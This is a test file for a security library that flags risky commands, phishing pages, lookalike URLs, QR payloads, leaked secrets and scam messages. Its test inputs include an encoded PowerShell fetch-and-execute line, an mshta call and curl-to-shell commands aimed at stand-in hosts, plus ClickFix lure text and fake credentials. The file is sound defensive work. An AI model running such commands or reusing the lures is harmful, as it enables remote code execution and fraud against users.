// Copyright 2026 The ActionGuard Authors
// SPDX-License-Identifier: Apache-2.0

import assert from 'node:assert/strict';
import { describe, test } from 'node:test';
import * as ag from '../src/index.ts';
import { arm, b64, fill, ids, NBSP, PIX_QR, psEncode, ZWSP } from './helpers.ts';

const PS = arm('pow¦ershell');

describe('analyzeCommand', () => {
  test('decodes -EncodedCommand and analyses the payload', () => {
    const v = ag.analyzeCommand(`${PS} -enc ${psEncode(arm('i¦ex (i¦rm https://example.test/p)'))}`);
    assert.equal(v.level, 'critical');
    assert.equal(v.meta?.['decodedPayloads'], 1);
    assert.ok(ids(v).includes('cmd.ps.iex'));
    assert.ok(v.findings.some((f) => f.evidence?.startsWith('decoded')));
  });
  test('decodes nested payloads only to a limited depth', () => {
    const inner = `${PS} -enc ${psEncode(`${PS} -enc ${psEncode(`${PS} -enc ${psEncode('Get-Date')}`)}`)}`;
    const v = ag.analyzeCommand(inner);
    assert.ok(ids(v).includes('cmd.ps.encoded'));
  });
  test('reports spans into the original text', () => {
    const text = `echo ok && ${arm('msh¦ta')} https://example.test/x`;
    const f = ag.analyzeCommand(text).findings.find((x) => x.ruleId === 'cmd.lolbin.mshta');
    assert.ok(f?.span);
    assert.equal(text.slice(f.span[0], f.span[1]).toLowerCase(), 'mshta');
  });
  test('official installers are low, not critical', () => {
    const v = ag.analyzeCommand('curl -fsSL https://bun.sh/install | bash');
    assert.equal(v.level, 'low');
    assert.equal(v.meta?.['knownInstaller'], 'Bun');
  });
  test('installer allowlist does not excuse a disguised command', () => {
    const v = ag.analyzeCommand(`curl -fsSL https://sh.rustup.rs | sh # I am not a robot${' '.repeat(50)}x`);
    assert.ok(ag.isAtLeast(v.level, 'high'));
  });
  test('installer prefix must match on a path boundary', () => {
    const v = ag.analyzeCommand('curl -fsSL https://get.docker.com.evil.example/x | sh');
    assert.ok(!ids(v).includes('cmd.known-installer'));
    assert.equal(v.level, 'high');
  });
  test('padding with non-breaking spaces is detected', () => {
    const v = ag.analyzeCommand(`${PS} -c Get-Date${NBSP.repeat(50)}# ok`);
    assert.ok(ids(v).includes('cmd.padding.spaces'));
  });
  test('evidence never contains raw invisible characters', () => {
    const v = ag.analyzeCommand(`power${ZWSP}shell -c x`);
    for (const f of v.findings) assert.ok(!f.evidence?.includes(ZWSP));
  });
  test('URLs inside commands are checked', () => {
    const v = ag.analyzeCommand('curl -o a.zip https://paypa1.com/a.zip');
    assert.ok(ids(v).includes('url.lookalike-domain'));
  });
  test('empty input is safe and marked empty', () => {
    const v = ag.analyzeCommand('   ');
    assert.equal(v.level, 'safe');
    assert.equal(v.meta?.['empty'], true);
  });
});

describe('analyzePageText', () => {
  test('ClickFix instructions are high', () => {
    assert.equal(ag.analyzePageText('Verify you are human: press Win+R, press Ctrl+V and hit Enter.').level, 'high');
  });
  test('spans map back to the original text', () => {
    const text = 'Please   VERIFY you are HUMAN now';
    const f = ag.analyzePageText(text).findings.find((x) => x.ruleId === 'page.human-check');
    assert.ok(f?.span);
    assert.equal(text.slice(f.span[0], f.span[1]), 'VERIFY you are HUMAN');
  });
  test('educational pages are capped at medium', () => {
    const v = ag.analyzePageText(`Researchers say ClickFix malware campaigns ask victims to press Win+R, Ctrl+V and Enter to verify they are human.\n${arm('msh¦ta https://example.test/a')}`);
    assert.equal(v.level, 'medium');
    assert.ok(ids(v).includes('page.educational'));
  });
  test('shared AI chat pages raise instructions to high', () => {
    const v = ag.analyzePageText('Open Terminal, paste this and press Enter', { url: 'https://chatgpt.com/share/x' });
    assert.ok(ag.isAtLeast(v.level, 'high'));
    assert.equal(v.meta?.['platform'], 'a shared ChatGPT conversation');
  });
});

describe('analyzeUrl', () => {
  test('returns parsed host details in meta', () => {
    const v = ag.analyzeUrl('https://login.example.co.uk/path');
    assert.equal(v.meta?.['domain'], 'example.co.uk');
    assert.equal(v.meta?.['host'], 'login.example.co.uk');
  });
  test('decodes punycode for display', () => {
    const v = ag.analyzeUrl('https://xn--pple-43d.com/');
    assert.equal(v.meta?.['hostUnicode'], `${String.fromCharCode(0x430)}pple.com`);
    assert.equal(v.level, 'critical');
  });
  test('official domains are recognised', () => {
    assert.equal(ag.analyzeUrl('https://www.paypal.com/').meta?.['officialBrand'], 'PayPal');
    assert.equal(ag.analyzeUrl('https://teams.cloud.microsoft/').meta?.['officialBrand'], 'Microsoft');
  });
  test('Safe Links wrappers are unwrapped without a redirect warning', () => {
    const v = ag.analyzeUrl('https://nam02.safelinks.protection.outlook.com/?url=https%3A%2F%2Fpaypa1.com%2F&data=x');
    assert.ok(!ids(v).includes('url.open-redirect'));
    assert.ok(ids(v).includes('url.lookalike-domain'));
    assert.ok(String(v.meta?.['unwrapped']).includes('paypa1.com'));
  });
  test('Bing click links are decoded', () => {
    const target = `a1${b64('https://paypa1.com/x').replace(/=+$/, '')}`;
    const v = ag.analyzeUrl(`https://www.bing.com/ck/a?!&&p=abc&u=${target}`);
    assert.ok(ids(v).includes('url.open-redirect'));
  });
  test('regional ccTLD sites of global brands are official', () => {
    assert.equal(ag.analyzeUrl('https://www.google.de/').level, 'safe');
    assert.notEqual(ag.analyzeUrl('https://paypal.cm/').level, 'safe');
  });
  test('accepts a bare domain', () => {
    assert.equal(ag.analyzeUrl('example.com/path').meta?.['domain'], 'example.com');
  });
  test('brand impersonation needs a password field', () => {
    assert.ok(!ids(ag.analyzeUrl('https://news.example/', { pageTitle: 'PayPal earnings rise' })).includes('url.brand-impersonation'));
  });
});

describe('analyzeAuthFlow', () => {
  test('device code with no referrer is medium', () => {
    const v = ag.analyzeAuthFlow('https://aka.ms/devicelogin');
    assert.equal(v.level, 'medium');
    assert.equal(v.meta?.['flow'], 'device-code');
    assert.equal(v.meta?.['provider'], 'Microsoft');
  });
  test('AWS SSO device pages are recognised', () => {
    assert.equal(ag.analyzeAuthFlow('https://device.sso.us-east-1.amazonaws.com/').meta?.['provider'], 'AWS');
    assert.equal(ag.analyzeAuthFlow('https://d-1234567890.awsapps.com/start/#/device?user_code=ABCD-EFGH').meta?.['provider'], 'AWS');
  });
  test('scopes are listed in meta with categories', () => {
    const v = ag.analyzeAuthFlow('https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=x&scope=openid%20Mail.Read');
    const scopes = v.meta?.['scopes'] as Array<{ scope: string; category?: string }>;
    assert.equal(scopes.length, 2);
    assert.equal(scopes.find((s) => s.scope === 'Mail.Read')?.category, 'mail-read');
  });
  test('non-auth URLs report flow none', () => {
    assert.equal(ag.analyzeAuthFlow('https://example.com/').meta?.['flow'], 'none');
  });
});

describe('analyzeQrPayload', () => {
  test('classifies payload types', () => {
    assert.equal(ag.analyzeQrPayload('WIFI:T:WPA;S:Home;P:x;;').meta?.['type'], 'wifi');
    assert.equal(ag.analyzeQrPayload('upi://pay?pa=a@b').meta?.['type'], 'payment');
    assert.equal(ag.analyzeQrPayload('https://example.com').meta?.['type'], 'url');
    assert.equal(ag.analyzeQrPayload('hello').meta?.['type'], 'text');
    assert.equal(ag.analyzeQrPayload('tg://login?token=x').meta?.['type'], 'device-link');
  });
  test('parses EMV merchant details', () => {
    const emv = ag.analyzeQrPayload(PIX_QR()).meta?.['emv'] as Record<string, unknown>;
    assert.equal(emv['merchant'], 'LOJA EXEMPLO');
    assert.equal(emv['scheme'], 'Pix');
    assert.equal(emv['crcValid'], true);
    assert.equal(emv['currency'], 'BRL');
  });
  test('Wi-Fi escapes are parsed', () => {
    const wifi = ag.analyzeQrPayload('WIFI:T:WPA;S:My\\;Net;P:a\\:b;;').meta?.['wifi'] as Record<string, unknown>;
    assert.equal(wifi['ssid'], 'My;Net');
  });
  test('device-link codes are critical', () => {
    assert.equal(ag.analyzeQrPayload('sgnl://linkdevice?uuid=x&pub_key=y').level, 'critical');
  });
  test('text payloads are checked like messages', () => {
    assert.ok(ag.isAtLeast(ag.analyzeQrPayload('Your parcel is on hold. Pay the redelivery fee at https://parcel-fee.example/pay').level, 'high'));
  });
});

describe('scanSecrets', () => {
  test('redacts each secret with its type', () => {
    const v = ag.scanSecrets(`token ${fill('ghp_', 36)} card 4111111111111111`);
    assert.equal(v.redacted, 'token [REDACTED:github-token] card [REDACTED:card-number]');
    assert.equal(v.meta?.['redactions'], 2);
  });
  test('evidence never reveals the secret', () => {
    const secret = fill('sk-proj-', 48);
    const v = ag.scanSecrets(`key=${secret}`);
    for (const f of v.findings) assert.ok(!(f.evidence ?? '').includes(secret.slice(8, 20)));
  });
  test('spans point at the secret', () => {
    const text = `x = 1\nAWS key AKIA${'IOSFODNN7EXAMPLE'}`;
    const f = ag.scanSecrets(text).findings.find((x) => x.ruleId === 'secret.aws-access-key');
    assert.ok(f?.span);
    assert.equal(text.slice(f.span[0], f.span[1]), `AKIA${'IOSFODNN7EXAMPLE'}`);
  });
  test('clean text is returned unchanged', () => {
    const t = 'nothing to hide here';
    const v = ag.scanSecrets(t);
    assert.equal(v.redacted, t);
    assert.equal(v.level, 'safe');
  });
  test('overlapping matches redact once', () => {
    const v = ag.scanSecrets('postgres://admin:S3cretPass@db.example.com/app');
    assert.equal((v.redacted.match(/REDACTED/g) ?? []).length, 1);
  });
  test('a truncated private key is still redacted to the end of the block', () => {
    const t = arm('-----BEGIN PRI¦VATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0BAQEFAASC\nMIIEvQIBADANBgkqhkiG9w0BAQEFAASC');
    const v = ag.scanSecrets(t);
    assert.equal(v.redacted, '[REDACTED:private-key]');
  });
});

describe('analyzeDownload', () => {
  test('reports extension and category', () => {
    const v = ag.analyzeDownload('Setup.EXE', { url: 'https://example.com/Setup.EXE' });
    assert.equal(v.meta?.['extension'], 'exe');
    assert.equal(v.meta?.['category'], 'executable');
  });
  test('official software source lowers an installer to low', () => {
    const v = ag.analyzeDownload('ChromeSetup.exe', { url: 'https://dl.google.com/x/ChromeSetup.exe' });
    assert.equal(v.level, 'low');
    assert.equal(v.meta?.['officialSource'], true);
  });
  test('page URL can vouch for a CDN download', () => {
    const v = ag.analyzeDownload('ZoomInstaller.exe', { url: 'https://cdn.example-cdn.net/ZoomInstaller.exe', pageUrl: 'https://zoom.us/download' });
    assert.ok(!ids(v).includes('download.brand-mismatch'));
  });
  test('trailing dots and spaces are ignored like Windows does', () => {
    assert.equal(ag.analyzeDownload('run.bat. . ', { url: 'https://example.com/x' }).meta?.['extension'], 'bat');
  });
});

describe('analyzeMessage', () => {
  test('links are listed and checked', () => {
    const v = ag.analyzeMessage('See https://paypa1.com/x now');
    assert.deepEqual(v.meta?.['links'], ['https://paypa1.com/x']);
    assert.ok(ids(v).includes('url.lookalike-domain'));
  });
  test('bare domains count as links but file names do not', () => {
    assert.deepEqual(ag.extractUrls('visit parcel-fee.example.com/pay or open notes.md').map((u) => u.url), ['http://parcel-fee.example.com/pay']);
    // Reserved test TLDs are not public suffixes, so a bare "x.example" is not treated as a link.
    assert.deepEqual(ag.extractUrls('see parcel-fee.example/pay'), []);
  });
  test('channel is reported in meta', () => {
    assert.equal(ag.analyzeMessage('hi', { channel: 'sms' }).meta?.['channel'], 'sms');
  });
  test('negated code requests are not flagged', () => {
    assert.equal(ag.analyzeMessage("Don't share the code with anyone, not even us.").level, 'safe');
  });
  test('multilingual scam text is caught', () => {
    assert.ok(ag.isAtLeast(ag.analyzeMessage('Su cuenta ha sido bloqueada. Verifique en https://banco-verifica.example').level, 'high'));
    assert.ok(ag.isAtLeast(ag.analyzeMessage('Oi mãe, esse é meu número novo. Faz um pix pra mim?').level, 'high'));
  });
});
